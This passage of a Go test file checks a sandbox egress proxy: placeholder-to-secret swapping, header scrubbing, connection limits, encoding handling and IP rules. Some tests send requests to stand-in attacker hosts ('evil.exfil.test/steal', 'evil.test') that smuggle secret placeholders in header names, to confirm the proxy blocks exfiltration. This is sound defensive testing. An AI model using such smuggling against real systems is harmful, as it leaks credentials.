		t.Fatalf("unswapped AI request incremented usage count: %d -> %d", uBeforeNoSwap.Requests, uAfterNoSwap.Requests)
	}

	// CONNECT inside TLS tunnel rejected with 405, wrong http:// scheme inside TLS rejected with 403.
	waitConnsDrained("connSem to drain before rawTLS")
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM(caPEM)
	rawTLS, err := tls.Dial("tcp", httpsAddr, &tls.Config{ServerName: "api.openai.test", RootCAs: pool})
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.WriteString(rawTLS, "CONNECT api.openai.test:443 HTTP/1.1\r\nHost: api.openai.test:443\r\n\r\n")
	if resp, err := http.ReadResponse(bufio.NewReader(rawTLS), &http.Request{Method: http.MethodConnect}); err != nil || resp.StatusCode != http.StatusMethodNotAllowed {
		t.Fatalf("CONNECT inside TLS: resp=%v err=%v, want 405", resp, err)
	}
	rawTLS.Close()
	waitConnsDrained("connSem to drain after rawTLS")

	rawTLS2, err := tls.Dial("tcp", httpsAddr, &tls.Config{ServerName: "api.openai.test", RootCAs: pool})
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.WriteString(rawTLS2, "GET http://api.openai.test/sse HTTP/1.1\r\nHost: api.openai.test\r\n\r\n")
	if resp, err := http.ReadResponse(bufio.NewReader(rawTLS2), nil); err != nil || resp.StatusCode != http.StatusForbidden {
		t.Fatalf("http:// inside TLS: resp=%v err=%v, want 403", resp, err)
	}
	rawTLS2.Close()
	waitConnsDrained("connSem to drain after rawTLS2")

	// Wrong https:// scheme on plain HTTP proxy rejected with 403.
	rawHTTP, err := net.Dial("tcp", httpAddr)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.WriteString(rawHTTP, "GET https://api.openai.test/x HTTP/1.1\r\nHost: api.openai.test\r\n\r\n")
	if resp, err := http.ReadResponse(bufio.NewReader(rawHTTP), nil); err != nil || resp.StatusCode != http.StatusForbidden {
		t.Fatalf("https:// on HTTP proxy: resp=%v err=%v, want 403", resp, err)
	}
	rawHTTP.Close()
	waitConnsDrained("httpConnSem to drain after rawHTTP")

	// Placeholder in invalid SNI is scrubbed from AuditEvent.Host.
	badTLS, err := tls.Dial("tcp", httpsAddr, &tls.Config{ServerName: ph + ".bad_host!", RootCAs: pool})
	if err == nil {
		badTLS.Close()
	}
	waitConnsDrained("connSem to drain after badTLS")
	events, _ := rec.snapshot()
	for _, ev := range events {
		if strings.Contains(strings.ToLower(ev.Host), strings.ToLower(ph)) {
			t.Fatalf("AuditEvent.Host leaked placeholder: %q", ev.Host)
		}
	}

	// Per-sandbox concurrency limit returns 429 on second simultaneous request.
	var closeGate sync.Once
	unlockGate := func() { closeGate.Do(func() { close(gate) }) }
	doneSlow := make(chan struct{})
	defer func() {
		unlockGate()
		<-doneSlow
	}()
	go func() {
		defer close(doneSlow)
		r, _ := http.NewRequest("GET", "https://api.openai.test/slow", nil)
		r.Header.Set("Authorization", "Bearer "+ph)
		if res, err := client.Do(r); err == nil {
			res.Body.Close()
		}
	}()
	waitForCondition(t, 2*time.Second, "slow request to acquire sem", func() bool {
		return len(st.sem) == 1
	})
	rSecond, _ := http.NewRequest("GET", "https://api.openai.test/sse", nil)
	rSecond.Header.Set("Authorization", "Bearer "+ph)
	client2 := guestHTTPSClient(t, httpsAddr, caPEM)
	resSecond, err := client2.Do(rSecond)
	unlockGate()
	<-doneSlow
	if err != nil {
		t.Fatal(err)
	}
	resSecond.Body.Close()
	if resSecond.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("second concurrent request status = %d, want 429", resSecond.StatusCode)
	}

	// Body-peek deadline expires with 408 on stalled request body.
	stalledConn, err := net.Dial("tcp", httpAddr)
	if err != nil {
		t.Fatal(err)
	}
	defer stalledConn.Close()
	_, _ = io.WriteString(stalledConn, "POST /upload HTTP/1.1\r\nHost: example.test\r\nContent-Length: 100\r\n\r\npartial")
	stalledResp, err := http.ReadResponse(bufio.NewReader(stalledConn), nil)
	if err != nil || stalledResp.StatusCode != http.StatusRequestTimeout {
		t.Fatalf("stalled body peek: resp=%v err=%v, want 408", stalledResp, err)
	}

	// aiTracker caps model length to 128 bytes and byModel cardinality to 64 with "other" overflow.
	tracker := newAITracker()
	longModel := strings.Repeat("m", 200)
	tracker.recordRequest("openai", longModel, 1, 1, true, time.Now())
	for i := 0; i < 80; i++ {
		tracker.recordRequest("openai", fmt.Sprintf("model-%d", i), 1, 1, true, time.Now())
	}
	snap := tracker.snapshot("s", true)
	if len(snap.ByModel) > maxModelsPerSandbox {
		t.Fatalf("byModel cardinality = %d, want <= %d", len(snap.ByModel), maxModelsPerSandbox)
	}
	if _, ok := snap.ByModel[overflowModelBucket]; !ok {
		t.Fatal("missing overflow bucket in byModel")
	}
	for _, mv := range snap.ByModel {
		if len(mv.Model) > maxModelNameLen {
			t.Fatalf("model name length = %d, want <= %d", len(mv.Model), maxModelNameLen)
		}
	}

	// usageTapReader releases backing buffers when jsonCapped / sseSkipping trigger.
	jsonTap := newUsageTapReader(io.NopCloser(bytes.NewReader(bytes.Repeat([]byte("a"), maxJSONUsageBytes+10))), "application/json", "openai", "", nil)
	_, _ = io.ReadAll(jsonTap)
	if !jsonTap.jsonCapped || jsonTap.jsonBuf.Cap() != 0 {
		t.Fatalf("jsonBuf retained cap=%d (capped=%v)", jsonTap.jsonBuf.Cap(), jsonTap.jsonCapped)
	}
	sseTap := newUsageTapReader(io.NopCloser(bytes.NewReader(bytes.Repeat([]byte("b"), maxSSELineBytes+10))), "text/event-stream", "openai", "", nil)
	_, _ = io.ReadAll(sseTap)
	if !sseTap.sseSkipping || sseTap.sseLineBuf.Cap() != 0 {
		t.Fatalf("sseLineBuf retained cap=%d (skipping=%v)", sseTap.sseLineBuf.Cap(), sseTap.sseSkipping)
	}

	// GetCertificate rejects disabled AI provider before minting a leaf cert.
	aiOffCA := func() {
		offMgr := NewManager(Options{Dialer: up.dialer(), UpstreamTLSConfig: up.upstreamTLS()})
		offHTTPS, _ := startTestListeners(t, offMgr)
		offPEM, _, err := offMgr.ApplyPolicy("sbx-aioff", netip.MustParseAddr("127.0.0.1"), Policy{
			SandboxID: "sbx-aioff",
			AIEnabled: false,
			Rules: []Rule{{
				Name: "oa", Kind: KindAIProvider, Provider: "openai", Placeholder: ph, Value: secret, Hosts: []string{"api.openai.test"},
			}},
		})
		if err != nil {
			t.Fatal(err)
		}
		offPool := x509.NewCertPool()
		offPool.AppendCertsFromPEM(offPEM)
		if c, err := tls.Dial("tcp", offHTTPS, &tls.Config{ServerName: "api.openai.test", RootCAs: offPool}); err == nil {
			c.Close()
			t.Fatal("TLS handshake succeeded for AI provider while aiEnabled=false")
		}
		_, _, caRef := offMgr.lookupByID("sbx-aioff")
		caRef.mu.Lock()
		_, minted := caRef.leaves["api.openai.test"]
		caRef.mu.Unlock()
		if minted {
			t.Fatal("leaf certificate was minted for AI provider while aiEnabled=false")
		}
	}
	aiOffCA()

	// SandboxCA.Destroy clears scalar safely under concurrent Sign calls.
	ca, err := NewSandboxCA("sbx-zero", nil)
	if err != nil {
		t.Fatal(err)
	}
	leaf, err := ca.MintLeaf("api.example.com", netip.Addr{}, false)
	if err != nil {
		t.Fatal(err)
	}
	signer := leaf.PrivateKey.(crypto.Signer)
	digest := make([]byte, 32)
	var swg sync.WaitGroup
	swg.Add(2)
	go func() {
		defer swg.Done()
		for i := 0; i < 20; i++ {
			_, _ = signer.Sign(rand.Reader, digest, crypto.SHA256)
		}
	}()
	go func() {
		defer swg.Done()
		ca.Destroy()
	}()
	swg.Wait()
	if _, err := signer.Sign(rand.Reader, digest, crypto.SHA256); err == nil {
		t.Fatal("leaf signer succeeded after SandboxCA.Destroy")
	}
}

func TestCaseInsensitiveHeaderNameScrubbingAndExfil(t *testing.T) {
	const (
		secShort  = "sk-live-abc123"
		secLong   = "sk-live-abc123-extra"
		secGoogle = "AIzaSyRealKey987"
	)
	secrets := []string{secShort, secLong, secGoogle}

	// Canonicalized response headers (via http.Header.Set / http.CanonicalHeaderKey) must be scrubbed
	// case-insensitively with longest-first precedence and without clobbering pre-existing colliding keys.
	for iter := 0; iter < 50; iter++ {
		h := make(http.Header)
		h.Set("X-Echo-REDACTED", "preexisting")
		h.Set("X-Echo-"+secShort, "v-short")
		h.Set("X-Echo-"+secLong, "v-long")
		h.Set("X-Echo-"+secGoogle, "v-google")
		h.Set("X-Custom-Keep", "unchanged")

		scrubHeaders(h, secrets)

		for k, vals := range h {
			lk := strings.ToLower(k)
			for _, bad := range []string{strings.ToLower(secShort), strings.ToLower(secLong), strings.ToLower(secGoogle), "-extra"} {
				if strings.Contains(lk, bad) {
					t.Fatalf("iter %d: header name %q leaked %q", iter, k, bad)
				}
			}
			for _, v := range vals {
				if strings.Contains(v, secShort) || strings.Contains(v, secGoogle) {
					t.Fatalf("iter %d: header value %q leaked secret", iter, v)
				}
			}
		}
		if got := h.Get("X-Custom-Keep"); got != "unchanged" {
			t.Fatalf("iter %d: non-matching header modified: got %q", iter, got)
		}
		if _, ok := h["X-Custom-Keep"]; !ok {
			t.Fatalf("iter %d: non-matching header key casing changed: %v", iter, h)
		}
		gotVals := h.Values("X-Echo-Redacted")
		wantSet := map[string]bool{"preexisting": true, "v-short": true, "v-long": true, "v-google": true}
		if len(gotVals) != len(wantSet) {
			t.Fatalf("iter %d: X-Echo-Redacted values = %v, want 4 merged entries", iter, gotVals)
		}
		for _, v := range gotVals {
			if !wantSet[v] {
				t.Fatalf("iter %d: unexpected X-Echo-Redacted value %q", iter, v)
			}
			delete(wantSet, v)
		}
		if len(wantSet) != 0 {
			t.Fatalf("iter %d: missing merged X-Echo-Redacted values: %v", iter, wantSet)
		}
	}

	// Non-canonical raw http.Header map collision must also append rather than overwrite.
	for iter := 0; iter < 50; iter++ {
		h := http.Header{
			"X-Echo-REDACTED":       []string{"preexisting"},
			"X-Echo-" + secShort:    []string{"v-short"},
			"X-Untouched-MixedCase": []string{"keep"},
		}
		scrubHeaders(h, []string{secShort})
		if len(h["X-Echo-REDACTED"]) != 2 {
			t.Fatalf("iter %d: non-canonical collision dropped values: %v", iter, h["X-Echo-REDACTED"])
		}
		if _, ok := h["X-Untouched-MixedCase"]; !ok {
			t.Fatalf("iter %d: non-matching key casing altered: %v", iter, h)
		}
	}

	// detectExfiltration must match placeholders inside canonicalized request header names case-insensitively.
	reqLower, _ := http.NewRequest("GET", "https://evil.test/x", nil)
	reqLower.Header.Set("X-Leak-blink-sec-lower-ph", "1")
	if _, leaked := detectExfiltration(reqLower, nil, []compiledRule{{Rule: Rule{Name: "r1", Placeholder: "blink-sec-lower-ph"}}}); !leaked {
		t.Fatal("detectExfiltration missed lowercase hyphenated placeholder in canonicalized header name")
	}
	reqMixed, _ := http.NewRequest("GET", "https://evil.test/x", nil)
	reqMixed.Header.Set("X-Leak-Blink_MixedCase_Ph", "1")
	if _, leaked := detectExfiltration(reqMixed, nil, []compiledRule{{Rule: Rule{Name: "r2", Placeholder: "Blink_MixedCase_Ph"}}}); !leaked {
		t.Fatal("detectExfiltration missed mixed-case placeholder in canonicalized header name")
	}

	// End-to-end net/http verification through the MITM proxy for canonicalized response headers
	// and canonicalized request-header exfiltration blocking.
	up := newTestUpstreamBundle(t)
	up.addHTTPS(t, "api.echo.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("X-Echo-REDACTED", "existing")
		w.Header().Set("X-Echo-"+secShort, "from-short")
		w.Header().Set("X-Echo-"+secGoogle, "from-google")
		w.Header().Set("X-Normal-Header", "ok")
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "ok")
	}))
	up.addHTTPS(t, "evil.exfil.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
	}))

	mgr := NewManager(Options{Dialer: up.dialer(), UpstreamTLSConfig: up.upstreamTLS()})
	httpsAddr, _ := startTestListeners(t, mgr)
	caPEM, _, err := mgr.ApplyPolicy("sbx-hdr-ci", netip.MustParseAddr("127.0.0.1"), Policy{
		SandboxID: "sbx-hdr-ci",
		AIEnabled: true,
		Rules: []Rule{
			{Name: "r-short", Placeholder: "blink-sec-ph-lower", Value: secShort, Header: "Authorization", Prefix: "Bearer ", Hosts: []string{"api.echo.test"}},
			{Name: "r-google", Placeholder: "Blink_Mixed_GooglePh", Value: secGoogle, Header: "X-Google-Key", Hosts: []string{"api.echo.test"}},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	client := guestHTTPSClient(t, httpsAddr, caPEM)

	req, _ := http.NewRequest("GET", "https://api.echo.test/check", nil)
	req.Header.Set("Authorization", "Bearer blink-sec-ph-lower")
	resp, err := client.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status = %d, want 200", resp.StatusCode)
	}
	for k := range resp.Header {
		lk := strings.ToLower(k)
		if strings.Contains(lk, strings.ToLower(secShort)) || strings.Contains(lk, strings.ToLower(secGoogle)) {
			t.Fatalf("end-to-end response header name %q leaked secret", k)
		}
	}
	if vals := resp.Header.Values("X-Echo-Redacted"); len(vals) != 3 {
		t.Fatalf("end-to-end X-Echo-Redacted values = %v, want 3 merged values", vals)
	}

	// Disallowed host carrying lowercase/hyphenated placeholder in canonicalized request header name must be 403.
	exfilReq, _ := http.NewRequest("GET", "https://evil.exfil.test/steal", nil)
	exfilReq.Header.Set("X-Smuggle-blink-sec-ph-lower", "1")
	exfilResp, err := client.Do(exfilReq)
	if err != nil {
		t.Fatal(err)
	}
	exfilResp.Body.Close()
	if exfilResp.StatusCode != http.StatusForbidden {
		t.Fatalf("canonicalized header exfil status = %d, want 403", exfilResp.StatusCode)
	}
}

func waitForCondition(t *testing.T, timeout time.Duration, desc string, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if cond() {
			return
		}
		time.Sleep(5 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for %s", desc)
}

func TestConnSemHeldUntilMITMAndHTTPConnsClose(t *testing.T) {
	up := newTestUpstreamBundle(t)
	up.addHTTPS(t, "api.connlim.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "ok")
	}))
	up.addHTTP(t, "plain.connlim.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "plain-ok")
	}))

	// MaxInFlightPerSandbox=1 -> connSem capacity=2, httpConnSem capacity=2.
	mgr := NewManager(Options{
		Dialer:                up.dialer(),
		UpstreamTLSConfig:     up.upstreamTLS(),
		MaxInFlightPerSandbox: 1,
	})
	httpsAddr, httpAddr := startTestListeners(t, mgr)
	caPEM, _, err := mgr.ApplyPolicy("sbx-connlim", netip.MustParseAddr("127.0.0.1"), Policy{
		SandboxID: "sbx-connlim",
		Rules:     []Rule{{Name: "r", Placeholder: "ph-conn", Value: "sec-conn-value", Header: "X-Key", Hosts: []string{"api.connlim.test"}}},
	})
	if err != nil {
		t.Fatal(err)
	}
	st, _, _ := mgr.lookupByID("sbx-connlim")
	if st == nil {
		t.Fatal("missing sandboxState")
	}
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM(caPEM)

	dialMITM := func() (*tls.Conn, error) {
		return tls.DialWithDialer(&net.Dialer{Timeout: 2 * time.Second}, "tcp", httpsAddr, &tls.Config{
			ServerName: "api.connlim.test",
			RootCAs:    pool,
		})
	}
	sendKeepAliveGET := func(c net.Conn, host string) *http.Response {
		t.Helper()
		if _, err := io.WriteString(c, "GET / HTTP/1.1\r\nHost: "+host+"\r\n\r\n"); err != nil {
			t.Fatalf("write GET: %v", err)
		}
		resp, err := http.ReadResponse(bufio.NewReader(c), nil)
		if err != nil {
			t.Fatalf("read response: %v", err)
		}
		_, _ = io.ReadAll(resp.Body)
		resp.Body.Close()
		return resp
	}

	// 1. Two open idle MITM TLS connections must keep holding both connSem slots until closed.
	c1, err := dialMITM()
	if err != nil {
		t.Fatalf("c1 dial: %v", err)
	}
	defer c1.Close()
	if resp := sendKeepAliveGET(c1, "api.connlim.test"); resp.StatusCode != http.StatusOK {
		t.Fatalf("c1 status = %d, want 200", resp.StatusCode)
	}
	c2, err := dialMITM()
	if err != nil {
		t.Fatalf("c2 dial: %v", err)
	}
	defer c2.Close()
	if resp := sendKeepAliveGET(c2, "api.connlim.test"); resp.StatusCode != http.StatusOK {
		t.Fatalf("c2 status = %d, want 200", resp.StatusCode)
	}

	// Verify both permits remain held after handleTLSConn has returned and connections sit idle.
	time.Sleep(30 * time.Millisecond)
	if got := len(st.connSem); got != 2 {
		t.Fatalf("idle MITM TLS connSem usage = %d, want 2", got)
	}

	// A 3rd transparent TLS connection must fail immediately while c1 and c2 are open.
	if c3, err := dialMITM(); err == nil {
		c3.Close()
		t.Fatal("3rd transparent MITM TLS connection succeeded while connSem was full")
	}

	// Explicit CONNECT while connSem is full must return 429 Too Many Requests.
	conn429, err := net.DialTimeout("tcp", httpAddr, 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.WriteString(conn429, "CONNECT api.connlim.test:443 HTTP/1.1\r\nHost: api.connlim.test:443\r\n\r\n")
	resp429, err := http.ReadResponse(bufio.NewReader(conn429), &http.Request{Method: http.MethodConnect})
	conn429.Close()
	if err != nil || resp429.StatusCode != http.StatusTooManyRequests {
		t.Fatalf("CONNECT when connSem full: resp=%v err=%v, want 429", resp429, err)
	}

	// Closing c1 must release its connSem slot promptly so a new MITM TLS connection succeeds.
	_ = c1.Close()
	waitForCondition(t, 2*time.Second, "connSem to release after c1 close", func() bool {
		return len(st.connSem) == 1
	})
	c4, err := dialMITM()
	if err != nil {
		t.Fatalf("c4 dial after c1 close: %v", err)
	}
	if resp := sendKeepAliveGET(c4, "api.connlim.test"); resp.StatusCode != http.StatusOK {
		t.Fatalf("c4 status = %d, want 200", resp.StatusCode)
	}
	_ = c2.Close()
	_ = c4.Close()
	waitForCondition(t, 2*time.Second, "connSem to drain to 0", func() bool {
		return len(st.connSem) == 0
	})

	// 2. Open idle CONNECT tunnels hold connSem (not httpConnSem) until closed.
	dialConnectMITM := func() (*tls.Conn, error) {
		raw, err := net.DialTimeout("tcp", httpAddr, 2*time.Second)
		if err != nil {
			return nil, err
		}
		if _, err := io.WriteString(raw, "CONNECT api.connlim.test:443 HTTP/1.1\r\nHost: api.connlim.test:443\r\n\r\n"); err != nil {
			raw.Close()
			return nil, err
		}
		br := bufio.NewReader(raw)
		resp, err := http.ReadResponse(br, &http.Request{Method: http.MethodConnect})
		if err != nil {
			raw.Close()
			return nil, err
		}
		if resp.StatusCode != http.StatusOK {
			raw.Close()
			return nil, fmt.Errorf("CONNECT status %d", resp.StatusCode)
		}
		tc := tls.Client(raw, &tls.Config{ServerName: "api.connlim.test", RootCAs: pool})
		if err := tc.Handshake(); err != nil {
			raw.Close()
			return nil, err
		}
		return tc, nil
	}
	t1, err := dialConnectMITM()
	if err != nil {
		t.Fatalf("t1 CONNECT: %v", err)
	}
	t2, err := dialConnectMITM()
	if err != nil {
		t1.Close()
		t.Fatalf("t2 CONNECT: %v", err)
	}
	waitForCondition(t, 2*time.Second, "CONNECT tunnels to hold connSem=2 and httpConnSem=0", func() bool {
		return len(st.connSem) == 2 && len(st.httpConnSem) == 0
	})
	if t3, err := dialConnectMITM(); err == nil {
		t3.Close()
		t.Fatal("3rd CONNECT tunnel succeeded while connSem was full")
	}
	_ = t1.Close()
	_ = t2.Close()
	waitForCondition(t, 2*time.Second, "CONNECT tunnels to release connSem to 0", func() bool {
		return len(st.connSem) == 0
	})

	// 3. Persistent plain-HTTP connections are bounded by httpConnSem and release on Close.
	h1, err := net.DialTimeout("tcp", httpAddr, 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer h1.Close()
	if resp := sendKeepAliveGET(h1, "plain.connlim.test"); resp.StatusCode != http.StatusOK {
		t.Fatalf("h1 status = %d, want 200", resp.StatusCode)
	}
	h2, err := net.DialTimeout("tcp", httpAddr, 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer h2.Close()
	if resp := sendKeepAliveGET(h2, "plain.connlim.test"); resp.StatusCode != http.StatusOK {
		t.Fatalf("h2 status = %d, want 200", resp.StatusCode)
	}
	waitForCondition(t, 2*time.Second, "httpConnSem=2", func() bool {
		return len(st.httpConnSem) == 2
	})
	h3, err := net.DialTimeout("tcp", httpAddr, 2*time.Second)
	if err == nil {
		_, _ = io.WriteString(h3, "GET / HTTP/1.1\r\nHost: plain.connlim.test\r\n\r\n")
		_ = h3.SetReadDeadline(time.Now().Add(time.Second))
		_, rerr := http.ReadResponse(bufio.NewReader(h3), nil)
		h3.Close()
		if rerr == nil {
			t.Fatal("3rd plain-HTTP persistent connection succeeded while httpConnSem was full")
		}
	}
	_ = h1.Close()
	waitForCondition(t, 2*time.Second, "httpConnSem to drop to 1 after h1 close", func() bool {
		return len(st.httpConnSem) == 1
	})
	h4, err := net.DialTimeout("tcp", httpAddr, 2*time.Second)
	if err != nil {
		t.Fatalf("h4 dial: %v", err)
	}
	if resp := sendKeepAliveGET(h4, "plain.connlim.test"); resp.StatusCode != http.StatusOK {
		t.Fatalf("h4 status = %d, want 200", resp.StatusCode)
	}
	_ = h2.Close()
	_ = h4.Close()
	waitForCondition(t, 2*time.Second, "httpConnSem to drain to 0", func() bool {
		return len(st.httpConnSem) == 0
	})
}

type countingReadCloser struct {
	r     io.Reader
	reads int
}

func (c *countingReadCloser) Read(p []byte) (int, error) {
	c.reads++
	return c.r.Read(p)
}

func (c *countingReadCloser) Close() error { return nil }

func TestDecodeResponseBodyPreValidationAndMatchedHostDefenses(t *testing.T) {
	// Direct unit check: unsupported tokens and excessive layer counts must fail BEFORE reading any byte.
	var gzBuf bytes.Buffer
	gw := gzip.NewWriter(&gzBuf)
	_, _ = io.WriteString(gw, "payload-must-stay-unread")
	_ = gw.Close()
	gzBytes := gzBuf.Bytes()

	for _, encodings := range [][]string{
		{"br", "gzip"},
		{"gzip", "br"},
		{"zstd", "deflate"},
		{"gzip", "gzip", "gzip"},
	} {
		cr := &countingReadCloser{r: bytes.NewReader(gzBytes)}
		if rc, err := decodeResponseBody(cr, encodings); err == nil {
			_ = rc.Close()
			t.Fatalf("decodeResponseBody(%v) unexpectedly succeeded", encodings)
		}
		if cr.reads != 0 {
			t.Fatalf("decodeResponseBody(%v) read %d times before rejecting unsupported encoding", encodings, cr.reads)
		}
	}

	// End-to-end MITM verification:
	// 1. Non-matched host returning "Content-Encoding: br, gzip" preserves full uncorrupted body bytes.
	// 2. Matched secret-rule host with dummy non-placeholder header STILL strips Range and fails closed (502) on unknown encoding.
	up := newTestUpstreamBundle(t)
	var mu sync.Mutex
	var sawRange string

	up.addHTTPS(t, "cdn.unmatched.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Encoding", "br, gzip")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write(gzBytes)
	}))
	up.addHTTPS(t, "api.secret.test", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		sawRange = r.Header.Get("Range")
		mu.Unlock()
		if r.URL.Path == "/brotli" {
			w.Header().Set("Content-Encoding", "br")
			w.WriteHeader(http.StatusOK)
			_, _ = io.WriteString(w, "compressed-bytes")
			return
		}
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "plain-ok")
	}))

	mgr := NewManager(Options{Dialer: up.dialer(), UpstreamTLSConfig: up.upstreamTLS()})
	httpsAddr, _ := startTestListeners(t, mgr)
	caPEM, _, err := mgr.ApplyPolicy("sbx-enc", netip.MustParseAddr("127.0.0.1"), Policy{
		SandboxID: "sbx-enc",
		Rules: []Rule{{
			Name:        "sec",
			Placeholder: "blink_ph_enc",
			Value:       "sk-real-enc-secret",
			Header:      "Authorization",
			Prefix:      "Bearer ",
			Hosts:       []string{"api.secret.test"},
		}},
	})
	if err != nil {
		t.Fatal(err)
	}
	// Disable automatic decompression on client transport so we can inspect raw wire bytes & headers.
	client := guestHTTPSClient(t, httpsAddr, caPEM)
	client.Transport.(*http.Transport).DisableCompression = true

	// 1. Unmatched host with "br, gzip": must forward intact bytes without consuming gzip header.
	reqUnmatched, _ := http.NewRequest("GET", "https://cdn.unmatched.test/multi", nil)
	respUnmatched, err := client.Do(reqUnmatched)
	if err != nil {
		t.Fatal(err)
	}
	gotRaw, _ := io.ReadAll(respUnmatched.Body)
	respUnmatched.Body.Close()
	if respUnmatched.StatusCode != http.StatusOK {
		t.Fatalf("unmatched br,gzip status = %d, want 200", respUnmatched.StatusCode)
	}
	if !bytes.Equal(gotRaw, gzBytes) {
		t.Fatalf("unmatched br,gzip body was truncated/corrupted: got %d bytes, want %d bytes", len(gotRaw), len(gzBytes))
	}

	// 2. Follow-up request to matched rule host with dummy Authorization value must still strip Range.
	reqDummyRange, _ := http.NewRequest("GET", "https://api.secret.test/range-check", nil)
	reqDummyRange.Header.Set("Authorization", "Bearer dummy-not-the-placeholder")
	reqDummyRange.Header.Set("Range", "bytes=0-4")
	respDummyRange, err := client.Do(reqDummyRange)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.ReadAll(respDummyRange.Body)
	respDummyRange.Body.Close()
	mu.Lock()
	gotRange := sawRange
	mu.Unlock()
	if gotRange != "" {
		t.Fatalf("Range header was forwarded on matched rule host with dummy header: %q", gotRange)
	}

	// 3. Follow-up request to matched rule host with dummy Authorization value must still fail closed (502) on unknown encoding.
	reqDummyBR, _ := http.NewRequest("GET", "https://api.secret.test/brotli", nil)
	reqDummyBR.Header.Set("Authorization", "Bearer dummy-not-the-placeholder")
	respDummyBR, err := client.Do(reqDummyBR)
	if err != nil {
		t.Fatal(err)
	}
	respDummyBR.Body.Close()
	if respDummyBR.StatusCode != http.StatusBadGateway {
		t.Fatalf("matched rule host with dummy header & Content-Encoding: br status = %d, want 502", respDummyBR.StatusCode)
	}
}

// A narrower policy ends proxied requests in flight to a destination it refuses (a streamed response included), keeps
// the ones it still allows, and ends at once a request registered after it to a refused destination.
func TestANarrowerPolicyEndsRequestsInFlight(t *testing.T) {
	mgr := NewManager(Options{})
	ip := netip.MustParseAddr("127.0.0.1")
	apply := func(hosts ...string) {
		t.Helper()
		if _, _, err := mgr.ApplyPolicy("sbx-a", ip, Policy{SandboxID: "sbx-a", Mode: ModeAllowlist, AllowHosts: hosts, AIEnabled: true}); err != nil {
			t.Fatal(err)
		}
	}
	apply("a.test", "b.test")
	ctxA, doneA := mgr.trackRequest(context.Background(), "sbx-a", "a.test", netip.Addr{}, false)
	defer doneA()
	ctxB, doneB := mgr.trackRequest(context.Background(), "sbx-a", "b.test", netip.Addr{}, false)
	defer doneB()
	if ctxA.Err() != nil || ctxB.Err() != nil {
		t.Fatal("an allowed request ended")
	}
	apply("a.test")
	if n := mgr.EndDisallowed("sbx-a"); n != 1 {
		t.Fatalf("ended %d requests, want 1", n)
	}
	if ctxA.Err() != nil {
		t.Fatal("a request the new policy still allows ended")
	}
	if ctxB.Err() == nil {
		t.Fatal("a request the new policy refuses kept running")
	}
	ctxC, doneC := mgr.trackRequest(context.Background(), "sbx-a", "b.test", netip.Addr{}, false)
	defer doneC()
	if ctxC.Err() == nil {
		t.Fatal("a request registered after the change to a refused host was not ended")
	}
	// With the policy gone the proxy refuses nothing.
	mgr.RemovePolicy("sbx-a")
	ctxD, doneD := mgr.trackRequest(context.Background(), "sbx-a", "b.test", netip.Addr{}, false)
	defer doneD()
	if ctxD.Err() != nil {
		t.Fatal("a request ended with no policy")
	}
}

// A sandbox's IP rules (issue 968) hold on the proxy's dials as on its slot: an allowed block always passes, a denied
// one is refused unless the allow-list named the host (an allowed host wins, as in E2B's allowOut over denyOut), and
// strict refuses everything else; a resolved name is checked address by address.
func TestTheProxyKeepsToASandboxsIPRules(t *testing.T) {
	rules := &IPRules{
		Allow:  []netip.Prefix{netip.MustParsePrefix("1.1.1.0/24")},
		Deny:   []netip.Prefix{netip.MustParsePrefix("93.184.216.0/24")},
		Strict: false,
	}
	open := &ipCheck{rules: rules}
	named := &ipCheck{rules: rules, named: true}
	strict := &ipCheck{rules: &IPRules{Allow: rules.Allow, Strict: true}}
	for _, c := range []struct {
		check *ipCheck
		addr  string
		want  bool
	}{
		{nil, "93.184.216.34", true},
		{open, "1.1.1.1", true},
		{open, "93.184.216.34", false},
		{open, "8.8.8.8", true},
		{named, "93.184.216.34", true},
		{strict, "1.1.1.1", true},
		{strict, "8.8.8.8", false},
	} {
		if got := c.check.admits(netip.MustParseAddr(c.addr)); got != c.want {
			t.Errorf("%+v admits %s = %v, want %v", c.check, c.addr, got, c.want)
		}
	}
	dialed := 0
	d := &SafeDialer{
		LocalIPs: func() []netip.Addr { return nil },
		LookupIP: func(context.Context, string) ([]netip.Addr, error) {
			return []netip.Addr{netip.MustParseAddr("93.184.216.34")}, nil
		},
		DialContext: func(context.Context, string, string) (net.Conn, error) {
			dialed++
			return nil, errors.New("dialed")
		},
	}
	if _, err := d.dialHostPort(context.Background(), "denied.example", "443", nil, open); err == nil || dialed != 0 {
		t.Fatalf("a name resolving to a denied block was dialed (%d): %v", dialed, err)
	}
	if _, err := d.dialHostPort(context.Background(), "93.184.216.34", "443", nil, open); err == nil || dialed != 0 {
		t.Fatalf("a denied address was dialed (%d): %v", dialed, err)
	}
	if _, err := d.dialHostPort(context.Background(), "denied.example", "443", nil, named); err == nil || dialed != 1 {
		t.Fatalf("a named host was not dialed (%d): %v", dialed, err)
	}
	m := NewManager(Options{})
	defer m.Close()
